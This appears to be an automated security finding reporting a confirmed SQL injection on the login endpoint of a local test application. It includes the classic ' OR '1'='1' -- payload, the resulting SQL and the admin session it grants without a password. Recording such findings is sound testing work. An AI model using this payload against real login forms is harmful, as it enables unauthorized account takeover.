Security finding owasp-002-finding (full report)
Title: SQL Injection -> Authentication Bypass
Vulnerability class: other
Target: http://127.0.0.1:4002
Endpoint / component: POST /api/login
Severity: medium
Verdict: confirmed
Proof of concept:
  Reproduction: POST http://127.0.0.1:4002/api/login with JSON body {"email": "' OR '1'='1' -- ", "password": "whatever"}
  Observed side effect: SQLi CONFIRMED: authenticated as ADMIN with no password.
  Tool: single-target PoC via GuardedRunner
  Evidence:
    -- Legit login as alice (correct creds):
    {"message":"login ok","session":"sess_2","user":{"id":2,"email":"alice@acme.test","role":"member"},"sqlExecuted":"SELECT id, email, role FROM users WHERE email = 'alice@acme.test' AND password = 'alice-password'"}
    -- Injection payload (no valid password):
       email = ' OR '1'='1' --
    {"message":"login ok","session":"sess_1","user":{"id":1,"email":"admin@acme.test","role":"admin"},"sqlExecuted":"SELECT id, email, role FROM users WHERE email = '' OR '1'='1' -- ' AND password = 'whatever'"}
    
    >>> SQLi CONFIRMED: authenticated as ADMIN with no password.
